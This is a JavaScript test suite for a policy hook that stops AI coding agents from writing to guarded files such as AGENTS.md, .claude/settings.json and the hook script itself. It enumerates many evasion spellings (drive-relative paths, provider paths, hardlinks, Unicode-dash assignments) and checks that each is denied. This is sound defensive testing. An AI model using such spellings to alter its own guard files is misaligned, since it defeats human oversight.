  for (const path of ['AGENTS.md', 'CLAUDE.md', '.claude/settings.json']) await put(root, path, 'x');
  const drive = root.slice(0, 2), top = basename(root);
  const shown = text => text.replaceAll(root, '<根>').replaceAll(top, '<根の名前>');
  const set = path => `Set-Content -Path ${path} -Value x`;
  // PowerShell（cmdlet の引数・リダイレクト・移ってからの書き込み・変数への代入）。[普通の書き方, 点で始まるドライブ相対の書き方]。
  const POWERSHELL = [
    [set('AGENTS.md'), set(`${drive}.\\AGENTS.md`)], [set('.git\\config'), `Set-Content -LiteralPath '${drive}.\\.git\\config' -Value x`], ["'x' > tools\\agent-hook.mjs", `'x' > ${drive}.\\tools\\agent-hook.mjs`],
    ["Out-File -FilePath 'AGENTS.md' -InputObject x", `Out-File -FilePath '${drive}.\\AGENTS.md' -InputObject x`], ["Copy-Item src\\a.txt 'AGENTS.md'", `Copy-Item src\\a.txt '${drive}.\\AGENTS.md'`],
    ['Move-Item src\\a.txt harness\\router.json', `Move-Item src\\a.txt ${drive}.\\harness\\router.json`], ['Add-Content CLAUDE.md x', `Add-Content ${drive}.\\CLAUDE.md x`], ['Clear-Content AGENTS.md', `Clear-Content ${drive}.\\AGENTS.md`],
    ['New-Item -ItemType File -Path tools\\x.mjs', `New-Item -ItemType File -Path ${drive}.\\tools\\x.mjs`], ['Remove-Item tools\\agent-hook.mjs', `Remove-Item ${drive}.\\tools\\agent-hook.mjs`], ['Rename-Item tools tools2', `Rename-Item ${drive}.\\tools tools2`],
    ['Set-Location tools; Set-Content agent-hook.mjs x', `Set-Location ${drive}.\\tools; Set-Content agent-hook.mjs x`], ["Push-Location '.git'; Set-Content config x", `Push-Location '${drive}.\\.git'; Set-Content config x`],
    // 親へ上がる形（C:..\<根の名前>\…）、provider の表記と重ねた形、点と区切りの書き方の違い、小文字のドライブ。
    [set("'AGENTS.md'"), set(`'${drive}..\\${top}\\AGENTS.md'`)], [set("'tools\\agent-hook.mjs'"), set(`'${drive}..\\${top}\\tools\\agent-hook.mjs'`)], [set("'tools\\agent-hook.mjs'"), set(`'FileSystem::${drive}.\\tools\\agent-hook.mjs'`)],
    [set("'tools\\agent-hook.mjs'"), set(`'${drive}.\\.\\tools\\agent-hook.mjs'`)], [set("'tools\\agent-hook.mjs'"), set(`'${drive}./tools/agent-hook.mjs'`)], [set("'tools\\agent-hook.mjs'"), set(`'${drive}.\\src\\..\\tools\\agent-hook.mjs'`)],
    [set("'tools\\agent-hook.mjs'"), set(`'${drive.toLowerCase()}.\\tools\\agent-hook.mjs'`)],
    // ほかの守る場所（実在の物・まだ無い受領証・場所に関係なく守る設定）。
    [set("'product.config.json'"), set(`'${drive}.\\product.config.json'`)], [set("'.harness\\x.json'"), set(`'${drive}.\\.harness\\x.json'`)], [set("'work\\reviews\\a.receipt.json'"), set(`'${drive}.\\work\\reviews\\a.receipt.json'`)],
    [set("'.claude\\settings.json'"), set(`'${drive}.\\.claude\\settings.json'`)],
    // 名前がファイルの場所の変数への代入（Set-Content と同じ deny）。
    [set("'tools\\agent-hook.mjs'"), `\${${drive}.\\tools\\agent-hook.mjs} = 'x'`], [set("'AGENTS.md'"), `\${${drive}.\\AGENTS.md} = 'x'`], [set("'.git\\config'"), `\${${drive}.\\.git\\config} += 'x'`],
    [set("'tools\\agent-hook.mjs'"), `\${FileSystem::${drive}.\\tools\\agent-hook.mjs} = 'x'`], ['Set-Location tools; Set-Content -Path agent-hook.mjs -Value x', `Set-Location tools; \${${drive}.\\agent-hook.mjs} = 'x'`],
    [set("'tools\\agent-hook.mjs'"), `\${${drive}..\\${top}\\tools\\agent-hook.mjs} = 'x'`],
  ];
  for (const [plain, spelled] of POWERSHELL) await assertSameDenial(root, powershellTool, plain, spelled, 'PowerShell', /シェルからも/);
  // bash（Git Bash）と、cmd の書き方（シェルの分からない端末の道具）。cd の行き先と git -C にも効く。
  const BASH = [
    ['echo x > tools/agent-hook.mjs', `echo x > ${drive}./tools/agent-hook.mjs`], ['cp src/a.txt AGENTS.md', `cp src/a.txt ${drive}./AGENTS.md`], ['git -C tools checkout -- agent-hook.mjs', `git -C ${drive}./tools checkout -- agent-hook.mjs`],
    ['rm tools/agent-hook.mjs', `rm '${drive}.\\tools\\agent-hook.mjs'`], ['cd tools && echo x > agent-hook.mjs', `cd ${drive}./tools && echo x > agent-hook.mjs`], ['echo x > tools/agent-hook.mjs', `echo x >& ${drive}./tools/agent-hook.mjs`],
    ['echo x > .git/config', `echo x > ${drive}../${top}/.git/config`],
  ];
  for (const [plain, spelled] of BASH) await assertSameDenial(root, bashTool, plain, spelled, 'bash', /シェルからも/);
  const TERMINAL = [
    ['echo x> tools\\agent-hook.mjs', `echo x> ${drive}.\\tools\\agent-hook.mjs`], ['copy src\\a.txt AGENTS.md', `copy src\\a.txt ${drive}.\\AGENTS.md`], ['del tools\\agent-hook.mjs', `del ${drive}.\\tools\\agent-hook.mjs`],
    ['cd tools && echo x> agent-hook.mjs', `cd ${drive}.\\tools && echo x> agent-hook.mjs`],
  ];
  for (const [plain, spelled] of TERMINAL) await assertSameDenial(root, terminalTool, plain, spelled, 'run_in_terminal', /シェルからも/);
  t.diagnostic(`比べた組（普通の書き方と、点で始まるドライブ相対の書き方）: ${POWERSHELL.length + BASH.length + TERMINAL.length}。それぞれ対話と loop`);
  // 守らない名前と、守る場所を読むだけの形は none のまま。
  const allowed = [
    powershellTool(set(`${drive}.\\src\\app.ts`)), powershellTool(`'x' > ${drive}.\\src\\out.txt`), powershellTool(`\${${drive}.\\src\\app.ts} = 'x'`), powershellTool(set(`'${drive}.gitignore'`)), powershellTool(set(`'${drive}..\\${top}\\src\\app.ts'`)),
    powershellTool(`Set-Location ${drive}.\\src; Set-Content a.txt x`), powershellTool(`Get-Content ${drive}.\\tools\\agent-hook.mjs`), powershellTool(`Copy-Item ${drive}.\\tools\\agent-hook.mjs src\\copy.mjs`), powershellTool(`Remove-Item ${drive}.\\src\\a.txt`),
    bashTool(`echo x > ${drive}./src/app.ts`), bashTool(`cp src/a.txt ${drive}./src/b.txt`), bashTool(`cat ${drive}./tools/agent-hook.mjs`), bashTool(`cd ${drive}./src && echo x > a.txt`),
    terminalTool(`echo x> ${drive}.\\src\\x.txt`), terminalTool(`copy src\\a.txt ${drive}.\\src\\b.txt`), terminalTool(`type ${drive}.\\tools\\agent-hook.mjs`),
  ];
  for (const payload of allowed) await assertNone(root, payload, shown(labelOf(payload)));
  // 編集の道具の C:.\… は、今までどおり deny（書かれたままの読み方が案件の外）。
  for (const [form, make] of EDIT_FORMS) {
    for (const path of [`${drive}.\\tools\\agent-hook.mjs`, `${drive}.\\AGENTS.md`, `${drive}.\\src\\app.ts`]) await assertDeny(root, make(path), null, `${form} ${path}`);
  }
  // 代表の形は hook を起動して確かめる（Claude Code の PowerShell・Bash の道具と Copilot の powershell）。
  for (const [provider, make] of [['claude', powershellTool], ['copilot', command => shellPayload('copilot', command)]]) {
    for (const command of [set(`${drive}.\\AGENTS.md`), `'x' > ${drive}.\\tools\\agent-hook.mjs`, `Set-Location ${drive}.\\tools; Set-Content agent-hook.mjs x`, `\${${drive}.\\tools\\agent-hook.mjs} = 'x'`, set(`'${drive}..\\${top}\\tools\\agent-hook.mjs'`)]) {
      const result = hook(root, provider, 'policy', make(command));
      assert.ok(denied(result), `${provider}: ${shown(command)}`);
      assert.match(result.permissionDecisionReason, /シェルからも/, `${provider}: ${shown(command)}`);
    }
    assert.equal(hookDecision(hook(root, provider, 'policy', make(set(`${drive}.\\src\\app.ts`)))), 'none', `${provider}: 守らない名前`);
  }
  assert.ok(denied(hook(root, 'claude', 'policy', bashTool(`echo x > ${drive}./tools/agent-hook.mjs`))), 'Bash の道具');
});

// hardlink を作る形のうち、今までの読み方が元を読み落としていた形: 束ねた・略した旗（- で始まる語を PowerShell の値を取る引数の略と読み、次の語を
// 値として取り込んでいた）、New-Item -ItemType HardLink の -Value、coreutils の link。
test('実体の場所 AC-07（hardlink を作る形の読み落とし）: 束ねた・略した旗の cp -lp・-li・-lP・--li と ln -Li、New-Item -ItemType HardLink の -Value、coreutils の link で、守る場所を元にした hardlink を作るコマンドは ln と同じ理由で deny。守らない場所を元にした形・symlink・パッケージの link（npm link など）・MSVC のリンカーの link は none のまま', async t => {
  const root = await fixture(t);
  for (const [path, value] of [['src/a.txt', 'a'], ['src/one.txt', '1'], ['AGENTS.md', '# 規約\n'], ['.git/config', 'x'], ['.claude/settings.json', '{}']]) await put(root, path, value);
  const absolute = name => join(root, ...name.split('/'));
  const shown = text => text.replaceAll(root, '<根>');
  const linkText = /を元にした hardlink（同じ中身を指す別の名前）は作れません/;
  // bash: [ln で書いた普通の形, 読み落としていた形]。理由の文（元の名前を含む）まで同じ。
  const BASH = [
    // 束ねた短い旗・略した長い旗の cp と ln（-p・-i・-P・-L・-n・-a は値を取らない）。
    ['ln AGENTS.md src/h.md', 'cp -lp AGENTS.md src/h.md'], ['ln tools/agent-hook.mjs src/h.mjs', 'cp -li tools/agent-hook.mjs src/h.mjs'], ['ln AGENTS.md src/h.md', 'cp --li AGENTS.md src/h.md'], ['ln AGENTS.md src/h.md', 'cp -lP AGENTS.md src/h.md'],
    ['cd tools && ln agent-hook.mjs ../src/h.mjs', 'cd tools && cp -lp agent-hook.mjs ../src/h.mjs'], ['ln .git/config src/c', 'cp -lp .git/config src/c'], ['ln harness/router.json src/r.json', 'cp -lp harness/router.json src/r.json'],
    ['ln CLAUDE.local.md src/x.md', 'cp -li CLAUDE.local.md src/x.md'], ['ln product.config.json src/p.json', 'cp -lP product.config.json src/p.json'], ['ln AGENTS.md src/h.md', 'ln -Li AGENTS.md src/h.md'], ['ln AGENTS.md src/h.md', 'ln -na AGENTS.md src/h.md'],
    // coreutils の link <元> <新しい名前>。
    ['ln AGENTS.md src/h.md', 'link AGENTS.md src/h.md'], ['ln AGENTS.md src/h.md', '/usr/bin/link AGENTS.md src/h.md'], ['ln AGENTS.md src/h.md', 'link.exe AGENTS.md src/h.md'], ['ln ./AGENTS.md src/h.md', 'link ./AGENTS.md src/h.md'],
    ['ln "AGENTS.md" src/h.md', 'link "AGENTS.md" src/h.md'], ['ln tools/agent-hook.mjs src/h.mjs', 'link tools/agent-hook.mjs src/h.mjs >& /dev/null'], ['cd tools && ln agent-hook.mjs ../src/h.mjs', 'cd tools && link agent-hook.mjs ../src/h.mjs'],
    ['ln .git/config src/c', 'link .git/config src/c'], ['ln product.config.json src/p.json', 'link product.config.json src/p.json'], ['ln .claude/settings.json src/s.json', 'link .claude/settings.json src/s.json'],
    ['ln CLAUDE.local.md src/x.md', 'link CLAUDE.local.md src/x.md'], ['ln harness/router.json src/r.json', 'link harness/router.json src/r.json'], ['ln ~+/AGENTS.md src/h.md', 'link ~+/AGENTS.md src/h.md'],
    ['ln /proc/self/cwd/AGENTS.md src/h.md', 'link /proc/self/cwd/AGENTS.md src/h.md'], ['sudo ln AGENTS.md src/h.md', 'sudo link AGENTS.md src/h.md'], ['env ln AGENTS.md src/h.md', 'env link AGENTS.md src/h.md'],
  ];
  for (const [plain, spelled] of BASH) await assertSameDenial(root, bashTool, plain, spelled, 'bash', linkText);
  // PowerShell: [fsutil hardlink create で書いた普通の形, New-Item -ItemType HardLink の -Value・link]。-ItemType は別名 -Type、-名前:値 の形、引用、順番の違いも読む。
  const POWERSHELL = [
    ['fsutil hardlink create src\\h.md AGENTS.md', 'New-Item -ItemType HardLink -Path src\\h.md -Value AGENTS.md'], ['fsutil hardlink create src\\h.md AGENTS.md', 'ni src\\h.md -ItemType HardLink -Value AGENTS.md'],
    ['fsutil hardlink create src\\h.md AGENTS.md', 'New-Item -Type HardLink -Path src\\h.md -Value AGENTS.md'], ['fsutil hardlink create src\\h.md AGENTS.md', 'New-Item -ItemType:HardLink -Path src\\h.md -Value:AGENTS.md'],
    ['fsutil hardlink create src\\h.md AGENTS.md', "New-Item -ItemType 'HardLink' -Path src\\h.md -Value 'AGENTS.md'"], ['fsutil hardlink create src\\h.md tools\\agent-hook.mjs', 'New-Item -ItemType "HardLink" -Path src\\h.md -Value "tools\\agent-hook.mjs"'],
    ['fsutil hardlink create src\\h.md AGENTS.md', `New-Item -ItemType HardLink -Path src\\h.md -Value '${absolute('AGENTS.md')}'`], ['fsutil hardlink create src\\h.md .\\tools\\agent-hook.mjs', 'New-Item -ItemType HardLink -Path src\\h.md -Value .\\tools\\agent-hook.mjs'],
    ['fsutil hardlink create src\\h.md AGENTS.md', "New-Item -ItemType HardLink -Path src\\h.md -Value 'FileSystem::AGENTS.md'"], ['fsutil hardlink create src\\h.md AGENTS.md', 'New-Item -Value AGENTS.md -ItemType HardLink -Path src\\h.md'],
    ['fsutil hardlink create src\\h.md AGENTS.md', 'New-Item -Path src\\h.md -Value AGENTS.md -ItemType HardLink'], ['fsutil hardlink create src\\h.md .git\\config', 'New-Item src\\h.md -Value .git\\config -ItemType HardLink'],
    ['fsutil hardlink create src\\h.md AGENTS.md', 'New-Item -ItemType hardlink -Path src\\h.md -Value AGENTS.md'], ['fsutil hardlink create src\\h.md AGENTS.md', 'New-Item -ItemType HARDLINK -Name h.md -Path src -Value AGENTS.md'],
    ['Set-Location tools; fsutil hardlink create ..\\src\\h.mjs agent-hook.mjs', 'Set-Location tools; New-Item -ItemType HardLink -Path ..\\src\\h.mjs -Value agent-hook.mjs'],
    ['fsutil hardlink create src\\h.md AGENTS.md', 'link AGENTS.md src\\h.md'], ['fsutil hardlink create src\\h.md AGENTS.md', 'link.exe AGENTS.md src\\h.md'],
  ];
  for (const [plain, spelled] of POWERSHELL) await assertSameDenial(root, powershellTool, plain, spelled, 'PowerShell', linkText);
  // 別の道具（シェルの分からない端末の道具、Bash の道具から起こした PowerShell）でも同じ。
  await assertSameDenial(root, terminalTool, 'ln AGENTS.md src/h.md', 'link AGENTS.md src/h.md', 'run_in_terminal', linkText);
  await assertSameDenial(root, terminalTool, 'fsutil hardlink create src\\h.md AGENTS.md', 'New-Item -ItemType HardLink -Path src\\h.md -Value AGENTS.md', 'run_in_terminal', linkText);
  await assertSameDenial(root, bashTool, 'ln AGENTS.md src/h.md', 'pwsh -Command "New-Item -ItemType HardLink -Path src/h.md -Value AGENTS.md"', 'bash から pwsh -Command', linkText);
  t.diagnostic(`比べた組（ln・fsutil hardlink create と、読み落としていた形）: ${BASH.length + POWERSHELL.length + 3}。それぞれ対話と loop`);
  // 今 deny の形は deny のまま（-Target と、2 字に略した -va は、今までも書込み先として止めていた）。
  for (const command of ['New-Item -ItemType HardLink -Path src\\h.md -Target AGENTS.md', 'New-Item -it HardLink src\\h.md -va AGENTS.md']) await assertDeny(root, powershellTool(command));
  for (const command of ['link cp src/a.txt tools/agent-hook.mjs', 'link rm tools/agent-hook.mjs']) await assertDeny(root, bashTool(command), /シェルからも/);
  // link の新しい名前（リンクを置く場所）が守る場所の時は、書き込み先の理由で deny。
  for (const command of ['link src/one.txt tools/x.mjs', 'link src/a.txt AGENTS.md']) await assertDeny(root, bashTool(command), /シェルからも/);
  // none のまま（bash）: 守らない場所を元にした hardlink、symlink、ただの写し、位置引数が 2 つでない link、
  // パッケージの結び付けなどの下位コマンドの link、MSVC のリンカー（link.exe）の日常の形。
  const allowed = [
    'cp -lp src/a.txt src/h.txt', 'cp -li src/a.txt src/h.txt', 'cp --li src/a.txt src/h.txt', 'cp -lpr src lib', 'ln -Li src/a.txt src/h.txt', 'ln -fi src/a.txt src/h.txt', 'link src/one.txt src/h3.txt',
    'ln -s AGENTS.md src/agents-link.md', 'ln -sfi AGENTS.md src/agents-link.md', 'ln -Lis AGENTS.md src/agents-link.md', 'cp -p src/a.txt src/b.txt', 'cp -pi AGENTS.md src/agents-copy.md', 'cp -na AGENTS.md src/agents-copy.md',
    'link AGENTS.md', 'link AGENTS.md src/h.md extra', 'link --help', 'link --version',
    'npm link', 'npm link ../pkg', 'npm link eslint tools', 'npm link AGENTS.md src/h.md', 'yarn link react react-dom', 'pnpm link --global', 'pnpm link ../tools', 'bun link', 'brew link node', 'ip link show tools', 'ip link set eth0 up',
    'npx link ../pkg', 'cargo link', 'vercel link', 'supabase link --project-ref abc', 'databricks bundle validate && npm link',
    'link /OUT:a.exe a.obj', 'link a.obj /OUT:a.exe', 'link /OUT:a.exe a.obj b.obj', 'link /DLL a.obj', 'link /nologo /OUT:build/app.exe build/main.obj', 'link @build/link.rsp /OUT:build/app.exe',
    'link.exe /nologo /OUT:build/app.exe build/main.obj build/util.obj', 'link.exe /OUT:tools.exe tools.obj',
  ];
  for (const command of allowed) await assertNone(root, bashTool(command));
  // none のまま（PowerShell・端末の道具）: HardLink でない種類の -Value（書き込む中身・symlink の行き先）、守らない場所を元にした HardLink、Copy-Item の別名の cp。
  for (const command of ['New-Item -ItemType SymbolicLink -Path src\\h.md -Value AGENTS.md', 'New-Item -ItemType File -Path src\\n.txt -Value AGENTS.md', 'New-Item -ItemType File -Path src\\n.txt -Value "see AGENTS.md"',
    'New-Item -ItemType Directory -Path src\\d', 'New-Item -ItemType HardLink -Path src\\h.txt -Value src\\a.txt', 'New-Item src\\n.txt -Value hardlink', 'New-Item -Path src\\n.txt -ItemType File -Value "x" -Force',
    'cp -lp AGENTS.md src\\h.md', 'cp -li src\\a.txt -Destination src\\b.txt', 'npm link', 'npm link ..\\pkg', 'link /OUT:a.exe a.obj', 'link a.obj /OUT:a.exe', 'link.exe /nologo /OUT:build\\app.exe build\\main.obj']) {
    await assertNone(root, powershellTool(command));
  }
  for (const command of ['link /OUT:a.exe a.obj', 'link a.obj /OUT:a.exe', 'link /nologo /OUT:build\\app.exe build\\main.obj', 'npm link', 'npm link ../pkg', 'yarn link react']) await assertNone(root, terminalTool(command));
  // 代表の形は hook を起動して確かめる（Claude Code の Bash・PowerShell の道具と Copilot の powershell）。
  for (const command of ['cp -lp AGENTS.md src/h.md', 'cp --li tools/agent-hook.mjs src/h.mjs', 'ln -Li AGENTS.md src/h.md', 'link AGENTS.md src/h.md']) {
    const result = hook(root, 'claude', 'policy', bashTool(command));
    assert.ok(denied(result), command);
    assert.match(result.permissionDecisionReason, linkText, command);
  }
  for (const [provider, make] of [['claude', powershellTool], ['copilot', command => shellPayload('copilot', command)]]) {
    for (const command of ['New-Item -ItemType HardLink -Path src\\h.md -Value AGENTS.md', 'ni src\\h.md -Type HardLink -Value tools\\agent-hook.mjs']) {
      const result = hook(root, provider, 'policy', make(command));
      assert.ok(denied(result), `${provider}: ${command}`);
      assert.match(result.permissionDecisionReason, linkText, `${provider}: ${command}`);
    }
    assert.equal(hookDecision(hook(root, provider, 'policy', make('New-Item -ItemType File -Path src\\n.txt -Value AGENTS.md'))), 'none', `${provider}: 書き込む中身の -Value`);
  }
  for (const command of ['npm link', 'link /OUT:a.exe a.obj', 'cp -lp src/a.txt src/h.txt']) assert.equal(hookDecision(hook(root, 'claude', 'policy', bashTool(command))), 'none', command);
});

// PowerShell は、en ダッシュ（U+2013）・em ダッシュ（U+2014）・横線（U+2015）を - と同じ字として読む（–= は -=、–– は --）。
test('実体の場所 AC-18（Unicode のダッシュ）: PowerShell が - と同じに読む en ダッシュ・em ダッシュ・横線で書いた –=・––（名前がファイルの場所の変数への代入）は、Set-Content と同じ理由で deny。守らない場所への代入と、引き算・比べる形は none のまま', async t => {
  const root = await spelledFixture(t);
  await put(root, 'AGENTS.md', '# 規約\n');
  const back = name => name.replaceAll('/', '\\'), absolute = name => join(root, ...name.split('/'));
  const shown = text => text.replaceAll(root, '<根>');
  const setContent = path => `Set-Content -Path '${path}' -Value x`;
  const same = (plain, spelled, label) => assertSameDenial(root, powershellTool, plain, spelled, label, /シェルからも/);
  const EN = '\u2013', EM = '\u2014', BAR = '\u2015';
  // 代入の形。name は波かっこの中の名前。
  const DASHED = [
    ['–=', name => `\${${name}} ${EN}= 1`], ['—=', name => `\${${name}} ${EM}= 1`], ['―=', name => `\${${name}} ${BAR}= 1`], ['空白なしの –=', name => `\${${name}}${EN}=1`],
    ['後ろの ––', name => `\${${name}}${EN}${EN}`], ['後ろの ——', name => `\${${name}}${EM}${EM}`], ['後ろの ――', name => `\${${name}}${BAR}${BAR}`], ['後ろの –– （空白あり）', name => `\${${name}} ${EN}${EN}`],
    ['- と混ぜた -–', name => `\${${name}}-${EN}`], ['– と混ぜた –-', name => `\${${name}}${EN}-`], ['– と — を混ぜた形', name => `\${${name}}${EN}${EM}`],
    ['前の ––', name => `${EN}${EN}\${${name}}`], ['前の ——（空白あり）', name => `${EM}${EM} \${${name}}`], ['前の -–', name => `-${EN}\${${name}}`],
    ['かっこの後ろの ––', name => `(\${${name}})${EN}${EN}`], ['かっこの前の ――', name => `${BAR}${BAR}(\${${name}})`], ['かっこで囲んだ左辺の –=', name => `(\${${name}}) ${EN}= 1`],
    ['ブロックの中の –=', name => `if ($true) { \${${name}} ${EN}= 1 }`], ['型の前置きと —=', name => `[int]\${${name}} ${EM}= 1`], ['文の間の ––', name => `$x = 1; \${${name}}${EN}${EN}; $y = 2`],
  ];
  // provider の表記の名前（どの OS でも読む）。絶対と、PowerShell を始めた場所から読む相対。同じ名前を -Path に書いた Set-Content と比べる。
  let pairs = 0;
  for (const name of [...GUARDED_PLACES, 'AGENTS.md']) {
    for (const spelled of [`FileSystem::${absolute(name)}`, `FileSystem::${back(name)}`]) {
      for (const [label, make] of name === GUARDED_PLACES[0] ? DASHED : DASHED.slice(0, 5)) { await same(setContent(spelled), make(spelled), `provider の表記 ${label}`); pairs += 1; }
    }
  }
  t.diagnostic(`比べた組（Set-Content と、Unicode のダッシュで書いた provider の表記の変数への代入）: ${pairs}。それぞれ対話と loop`);
  // 守らない場所への代入、ファイルでない変数、引き算・符号・比べる形（読むだけ）は none のまま。
  const hookFile = absolute('tools/agent-hook.mjs');
  const allowed = [
    `\${FileSystem::${absolute('src/app.ts')}} ${EN}= 1`, `\${FileSystem::${absolute('src/app.ts')}}${EM}${EM}`, `${BAR}${BAR}\${FileSystem::${absolute('src/app.ts')}}`, `\${FileSystem::src\\app.ts} ${EN}= 1`,
    `$i${EN}${EN}`, `$total ${EN}= 1`, `$env:FOO ${EM}= 1`, `${EN}${EN}$x`,
    `$x = \${FileSystem::${hookFile}} ${EN} 1`, `$x = \${FileSystem::${hookFile}} ${EM} 1`, `$x = ${EN} \${FileSystem::${hookFile}}`, `if (\${FileSystem::${absolute('AGENTS.md')}} ${EN}eq 1) { }`,
    `$x = \${FileSystem::${absolute('AGENTS.md')}} ${EN}replace 'a', 'b'`,
  ];
  for (const command of allowed) await assertNone(root, powershellTool(command), shown(command));
  // 代表の形は hook を起動して確かめる（Claude Code の PowerShell の道具と Copilot の powershell）。
  const providers = [['claude', powershellTool], ['copilot', command => shellPayload('copilot', command)]];
  for (const [provider, make] of providers) {
    for (const command of [`\${FileSystem::${hookFile}} ${EN}= 1`, `\${FileSystem::${absolute('.git/config')}}${EM}${EM}`, `${BAR}${BAR}\${FileSystem::${hookFile}}`]) {
      const result = hook(root, provider, 'policy', make(command));
      assert.ok(denied(result), `${provider}: ${shown(command)}`);
      assert.match(result.permissionDecisionReason, /シェルからも/, `${provider}: ${shown(command)}`);
    }
    assert.equal(hookDecision(hook(root, provider, 'policy', make(`\${FileSystem::${absolute('src/app.ts')}} ${EN}= 1`))), 'none', `${provider}: 守らない場所`);
  }
  if (process.platform !== 'win32') { t.diagnostic('ドライブの名前の変数（${C:\\…}・$C:名前）は Windows の書き方なので、Windows でだけ確かめる'); return; }
  // ドライブの名前（Windows）。絶対（${C:\…\tools\agent-hook.mjs}）と、移った後のドライブ相対（$C:config）。
  const drive = root.slice(0, 2);
  let drivePairs = 0;
  for (const name of [...GUARDED_PLACES, 'AGENTS.md']) {
    for (const [label, make] of name === GUARDED_PLACES[0] ? DASHED : DASHED.slice(0, 5)) { await same(setContent(absolute(name)), make(absolute(name)), `ドライブの名前 ${label}`); drivePairs += 1; }
  }
  for (const [plain, spelled] of [
    ['Set-Location .git; Set-Content -Path config -Value x', `Set-Location .git; $${drive}config ${EN}= 1`], ['Set-Location .git; Set-Content -Path config -Value x', `Set-Location .git; $${drive}config${EM}${EM}`],
    ['Set-Location tools; Set-Content -Path agent-hook.mjs -Value x', `Set-Location tools; \${${drive}agent-hook.mjs} ${BAR}= 1`], [setContent('tools\\agent-hook.mjs'), `${EN}${EN}\${${drive}tools\\agent-hook.mjs}`],
  ]) { await same(plain, spelled, 'ドライブ相対'); drivePairs += 1; }
  // 別のシェルへ渡す形（bash から pwsh -Command '…'）。
  await assertSameDenial(root, bashTool, `pwsh -Command "Set-Content -Path '${hookFile}' -Value x"`, `pwsh -Command '\${${hookFile}} ${EN}= 1'`, 'bash から pwsh -Command に渡す形', /シェルからも/);
  t.diagnostic(`比べた組（Set-Content と、Unicode のダッシュで書いたドライブの名前の変数への代入）: ${drivePairs + 1}。それぞれ対話と loop`);
  const outside = [`\${${absolute('src/app.ts')}} ${EN}= 1`, `\${${absolute('src/app.ts')}}${EN}${EN}`, `${EM}${EM}(\${${absolute('src/app.ts')}})`, `Set-Location src; $${drive}notes ${EN}= 1`,
    `$x = \${${hookFile}} ${EN} 1`, `$x = 1 ${EN} (\${${hookFile}})`, `if (\${${absolute('AGENTS.md')}} ${EN}eq 1) { }`];
  for (const command of outside) await assertNone(root, powershellTool(command), shown(command));
  for (const [provider, make] of providers) {
    for (const command of [`\${${hookFile}} ${EN}= 1`, `\${${hookFile}}${EN}${EN}`, `Set-Location .git; $${drive}config ${EM}= 1`]) {
      const result = hook(root, provider, 'policy', make(command));
      assert.ok(denied(result), `${provider}: ${shown(command)}`);
      assert.match(result.permissionDecisionReason, /シェルからも/, `${provider}: ${shown(command)}`);
    }
    assert.equal(hookDecision(hook(root, provider, 'policy', make(`\${${absolute('src/app.ts')}} ${EN}= 1`))), 'none', `${provider}: 守らない場所`);
  }
});

// ---- 実際のシェルとの突き合わせ ----
// 使い捨ての案件（一時フォルダー）で bash と PowerShell を実際に起こし、同じ場所を指す別の書き方が、本当にその場所へ書く事を確かめる。
// 実際に書かせるのは、守らない場所（src/ の下）の印の名前だけ。守る場所（tools/ の下）へは実際には書かせず、同じ書き方でフォルダーの名前だけを
// tools に替えたコマンドの判定を確かめる（シェルから見ると、src と tools はフォルダーの名前が違うだけ）。
// - 印が src/ の下にできた書き方: 判定は、src/ の形で none、tools/ の形で deny（行き先が変数の形は、対話で ask・無人で deny）。
// - 印ができなかった書き方（その環境のシェルが、その書き方ではその場所に書かない）: 理由を出力して読み飛ばす。
// Windows の bash は Git Bash を使う（C:\Windows\System32\bash.exe は WSL の入口で、見えるファイルシステムが違う）。
function realBash() {
  if (process.platform !== 'win32') return 'bash';
  const candidates = [];
  // git --exec-path は <Git の根>/mingw64/libexec/git-core。
  const exec = spawnSync('git', ['--exec-path'], { encoding: 'utf8' });
  if (exec.status === 0 && exec.stdout.trim()) { const top = resolve(exec.stdout.trim(), '..', '..', '..'); candidates.push(join(top, 'bin', 'bash.exe'), join(top, 'usr', 'bin', 'bash.exe')); }
  for (const folder of [process.env.ProgramFiles, process.env['ProgramFiles(x86)'], process.env.LOCALAPPDATA && join(process.env.LOCALAPPDATA, 'Programs')]) if (folder) candidates.push(join(folder, 'Git', 'bin', 'bash.exe'));
  return candidates.find(path => existsSync(path)) ?? null;
}

test('実体の場所 AC-16: 実際のシェル（bash・PowerShell）で、別の書き方（ストリームの指定・FileSystem::・/proc/cygdrive・/proc/self/cwd・~+・>& ファイル・前置きの \\??\\・変数への代入）が守らない場所（src/）に印を作る事を確かめ、その書き方の判定が、守らない場所では none、守る場所（tools/）では deny', async t => {
  const root = await spelledFixture(t);
  const win = process.platform === 'win32';
  const posixRoot = win ? `/${root[0].toLowerCase()}${root.slice(2).replaceAll('\\', '/')}` : root;
  const drive = root.slice(0, 2);
  const shown = text => text.replaceAll(posixRoot, '<根>').replaceAll(root, '<根>');
  const listing = folder => readdirSync(join(root, folder), { recursive: true }).map(String).sort().join('\n');
  const guardedBefore = listing('tools');
  const verified = [], skipped = [];
  let serial = 0;
  // 1 つの書き方を確かめる。make(フォルダー, 印の名前) がコマンド。
  // variable: 行き先が変数の形（守る場所では、対話で ask・無人で deny）。plain: 印の名前に . と - を使わない（波かっこの無い変数の名前に書ける字だけ）。
  async function check(shell, label, tool, run, make, { variable = false, plain = false } = {}) {
    serial += 1;
    const name = plain ? `m16x${serial}` : `m16-${serial}.txt`;
    const command = make('src', name), guarded = make('tools', name);
    const result = run(command);
    if (!existsSync(join(root, 'src', name))) {
      skipped.push(`${shell} ${label}`);
      t.diagnostic(`読み飛ばし（${shell} ${label}）: この環境では、この書き方で src/ の下に印ができない（終了コード ${result.status ?? result.error?.code}）: ${shown(command)}`);
      return;
    }
    await assertNone(root, tool(command), `${shell} ${label}: ${shown(command)}`);
    if (variable) await assertAskThenDeny(root, tool(guarded), null, `${shell} ${label}: ${shown(guarded)}`);
    else await assertDeny(root, tool(guarded), /シェルからも/, `${shell} ${label}: ${shown(guarded)}`);
    verified.push(`${shell} ${label}`);
  }
  // bash。
  const bash = realBash();
  const ostype = bash ? (spawnSync(bash, ['-c', 'echo $OSTYPE'], { encoding: 'utf8', timeout: 20000 }).stdout ?? '').trim() : '';
  if (!bash || !ostype || (win && !/^(?:msys|cygwin)/.test(ostype))) {
    t.diagnostic(`読み飛ばし（bash）: ${bash ? `bash の OSTYPE が ${ostype || '読めない'}（Windows では Git Bash・Cygwin の bash だけを使う）` : 'bash が見つからない'}`);
  } else {
    t.diagnostic(`bash: ${(spawnSync(bash, ['--version'], { encoding: 'utf8', timeout: 20000 }).stdout ?? '').split('\n')[0]}（OSTYPE ${ostype}）`);
    const run = command => spawnSync(bash, ['-c', command], { cwd: root, encoding: 'utf8', timeout: 20000 });
    const forms = [
      // >& ファイル。
